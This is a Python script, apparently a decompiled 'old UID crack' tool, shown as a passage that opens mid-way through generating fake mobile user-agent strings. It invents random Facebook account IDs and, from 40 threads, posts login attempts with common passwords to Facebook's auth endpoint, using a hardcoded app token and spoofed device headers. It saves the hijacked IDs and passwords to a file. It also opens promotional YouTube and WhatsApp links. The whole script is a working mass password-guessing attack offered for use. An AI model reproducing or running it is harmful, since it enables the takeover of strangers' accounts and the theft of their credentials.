    ugent3 = f'Mozilla/5.0 (Linux; U; Android {str(rr(4, 12))}; {str(rc(basa))}; Redmi 5 Plus Build/N2G47H) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/{str(rr(40, 104))}.0.{str(rr(3900, 4900))}.{str(rr(40, 150))}.{str(rc(miui_v1))}{str(rc(miui_v2))}{str(rc(miui_v3))} {str(rc(aZ))}{str(rr(1, 1000))}'
    memekk = random.choice([ugent1, ugent2, ugent3])
    ugen.append(memekk)
for xffd in range(10000):
    a = 'Mozilla/5.0 (Symbian/3; Series60/'
    b = random.randrange(1, 9)
    c = random.randrange(1, 9)
    d = 'Nokia'
    e = random.randrange(100, 9999)
    f = '/110.021.0028; Profile/MIDP-2.1 Configuration/CLDC-1.1 ) AppleWebKit/535.1 (KHTML, like Gecko) NokiaBrowser/'
    g = random.randrange(1, 9)
    h = random.randrange(1, 4)
    i = random.randrange(1, 4)
    j = random.randrange(1, 4)
    k = 'Mobile Safari/535.1'
    uaku = f'{a}{b}.{c} {d}{e}{f}{g}.{h}.{i}.{j} {k}'
    ugen.append(uaku)
    aa = 'Mozilla/5.0 (iPhone; CPU iPhone OS 12_4 like Mac OS X)'
    b = random.choice(['6', '7', '8', '9', '10', '11', '12'])
    c = ' en-us; GT-'
    d = random.choice(['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z'])
    e = random.randrange(1, 999)
    f = random.choice(['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z'])
    g = 'AppleWebKit/605.1.15 (KHTML, like Gecko) Chrome/'
    h = random.randrange(73, 100)
    i = '0'
    j = random.randrange(4200, 4900)
    k = random.randrange(40, 150)
    l = 'Mobile/15E148 Safari/605.1'
    uaku2 = f'{aa} {b}; {c}{d}{e}{f}) {g}{h}.{i}.{j}.{k} {l}'
    ugen.append(uaku2)
for t in range(10000):
    aa = 'Mozilla/5.0 (Linux; Android 7.0; '
    b = random.choice(['8.1.0', '4', '5', '6', '7', '8', '9', '10', '11', '12'])
    c = 'Hisense F102) '
    d = random.choice(['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z'])
    e = random.randrange(1, 999)
    f = random.choice(['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z'])
    g = 'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.67'
    h = random.randrange(73, 100)
    i = '0'
    j = random.randrange(4200, 4900)
    k = random.randrange(40, 150)
    l = 'Mobile Safari/537.36'
    uaku = f'{aa} {b}; {c}{d}{e}{f}) {g}{h}.{i}.{j}.{k} {l}'
    ugen.append(uaku)
for agent in range(10000):
    aa = 'Mozilla/5.0 (Linux; Android 6.0.1;'
    b = random.choice(['6', '7', '8', '9', '10', '11', '12'])
    c = 'en-us; 10; T-Mobile myTouch 3G Slide Build/'
    d = random.choice(['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z'])
    e = random.randrange(1, 999)
    f = random.choice(['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z'])
    g = 'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.99'
    h = random.randrange(73, 100)
    i = '0'
    j = random.randrange(4200, 4900)
    k = random.randrange(40, 150)
    l = 'Mobile Safari/533.1'
    fullagnt = f'{aa} {b}; {c}{d}{e}{f}) {g}{h}.{i}.{j}.{k} {l}'
    ugen.append(fullagnt)

def windows():
    uaaaaa = '[FBAN/FB4A;FBAV/' + str(random.randint(11, 99)) + '.0.0.' + str(random.randint(1111, 9999)) + ';FBBV/' + str(random.randint(1111111, 9999999)) + ';[FBAN/FB4A;FBAV/240.0.0.38.121;FBBV/174075079;FBRV/0;FBPN/com.facebook.katana;FBLC/en_GB;FBMF/Oppo;FBBD/Oppo;FBDV/R8106;FBSV/4.4.4;FBCA/armeabi-v7a:armeabi;FBDM/{density=2.0,width=1080,height=1920};FB_FW/1;]'
green = '[1;32m'
white = '[1;97m'
red = '[38;5;160m'
xd = f'{white}[{green}={white}]'
xd1 = f'{white}[{green}1{white}]'
xd2 = f'{white}[{green}2{white}]'
xd0 = f'{white}[{green}0{white}]'
xdx = f'{white}[{green}?{white}]'

def clear():
    os.system('clear')
    print(logo)

def linex():
    print(f"{white}{'-------------------------------------------------'}")
logo = '\n.d8888. db    db d8888b. db   db  .d8b.  d8b   db \n88\'  YP 88    88 88  `8D 88   88 d8\' `8b 888o  88 \n`8bo.   88    88 88   88 88ooo88 88ooo88 88V8o 88 \n  `Y8b. 88    88 88   88 88~~~88 88~~~88 88 V8o88 \ndb   8D 88b  d88 88  .8D 88   88 88   88 88  V888 \n`8888Y\' ~Y8888P\' Y8888D\' YP   YP YP   YP VP   V8P \n[1;37m-------------------------------------------------[1;33m\n[1;33m Admin       : [1;92m SUDH9N X MONSTER\n[1;33m OWNER       : [1;92m SUDH9N\n[1;33m Version     : [1;92m V/15.6\n[1;33m Tool Type   : [1;92m FREE\n[1;37m-------------------------------------------------[1;33m'

def ____main_____():
    clear()
    print(f'{xd1} START OLD UID CRACK ')
    print(f'{xd0} EXIT OLD UID CRACK ')
    linex()
    ___option___ = input(f'{xdx} SELECTED : ')
    if ___option___ in ['1']:
        os.system('xdg-open https://youtube.com/@sudhanshutracker45?si=lbR708heAfLkTVbS')
        _____OLD_____()
    else:  # inserted
        exit(f'{xd} WRONG OPTION SELECTED BROH.....! ')

def _____OLD_____():
    clear()
    os.system('xdg-open https://chat.whatsapp.com/LvzFL7Cxxl335Xeoe8AlQo')
    print(f'{xd} EXAMPLE : 5555 | 7777 | 9999 | 99999 ')
    linex()
    limit = int(input(f'{xdx} ENTER CRACK LIMIT : '))
    ___pot___ = '10000'
    for ixx in range(int(limit)):
        khalifa = str(random.choice(range(1000000000, 1999999999)))
        user.append(khalifa)
    with ThreadPool(max_workers=40) as ____iloveyou____:
        clear()
        tl = str(len(user))
        print(f'{xd} TOTAL CRACK LIMIT :{green} {tl} ')
        print(f'{xd} YOUR CRACK STARTED........ ')
        linex()
        for lover in user:
            ids = ___pot___ + lover
            passlist = ['123456', '1234567', '12345678', '123456789', '123123', '143143']
            ____iloveyou____.submit(_____method_____, ids, passlist)
    linex()
    print(f"{white}{'-----------------------------------------------'}")
    print(f'{xd} THE PROCESS HAS COMPLETED')
    print(f'{xd} TOTAL OK UID :{green} ' + str(len(oks)))
    print(f"{white}{'-----------------------------------------------'}")
    exit()

def _____method_____(ids, passlist):
    global loop  # inserted
    sys.stdout.write('\r\r[1;37m[SUDH9N-XD] %s|[1;32mOK:-%s ' % (loop, len(oks)))
    sys.stdout.flush()
    windows = random.choice(ugen)
    try:
        for pas in passlist:
            data = {'adid': str(uuid.uuid4()), 'email': ids, 'password': pas, 'cpl': 'true', 'credentials_type': 'device_based_login_password', 'source': 'device_based_login', 'error_detail_type': 'button_with_disabled', 'format': 'json', 'generate_session_cookies': '1', 'generate_analytics_claim': '1', 'generate_machine_id': '1', 'family_device_id': str(uuid.uuid4()), 'advertiser_id': str(uuid.uuid4()), 'locale': 'en_US', 'client_country_code': 'US', 'device_id': str(uuid.uuid4()), 'method': 'auth.login', 'api_key': '882a8490361da98702bf97a021ddc14d', 'fb_api_req_friendly_name': 'authenticate', 'fb_api_caller_class': 'com.facebook.account.login.protocol.Fb4aAuthHandler'}
            head = {'content-type': 'application/x-www-form-urlencoded', 'Host': 'b-graph.facebook.com', 'x-fb-sim-hni': str(random.randint(20000, 40000)), 'X-FB-Connection-Type': 'WIFI', 'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32', 'user-agent': windows, 'x-fb-net-hni': str(random.randint(20000, 40000)), 'x-fb-device-group': '5120', 'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid=d29d67d37eca387482a8a5b740f84f62', 'x-fb-connection-bandwidth': str(random.randint(20000000, 30000000)), 'X-FB-Server-Cluster': 'True', 'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62', 'x-fb-friendly-name': 'ViewerReactionsMutation', 'X-FB-Request-Analytics-Tags': 'graphservice', 'accept-encoding': 'gzip, deflate', 'x-fb-http-engine': 'Liger'}
            url = 'https://graph.facebook.com/auth/login'
            response = requests.post(url, data=data, headers=head, verify=True).json()
            if 'access_token' in response:
                print('\r\r[1;32m[SUDH9N-OK] ' + ids + ' | ' + pas + '[1;97m')
                open('/sdcard/SUDH9N-OLD-OK.txt', 'a').write(ids + '|' + pas + '\n')
                oks.append(ids)
                break
            if 'www.facebook.com' in response.get('error', {}).get('message', ''):
                print('\r\r[1;32m[SUDH9N-OK] ' + ids + ' | ' + pas + '[1;97m')
                open('/sdcard/SUDH9N-OLD-OK.txt', 'a').write(ids + '|' + pas + '\n')
                oks.append(ids)
                break
            pass
        loop += 1
    except Exception as e:
        return None
    else:  # inserted
        pass
if __name__ == '__main__':
    ____main_____()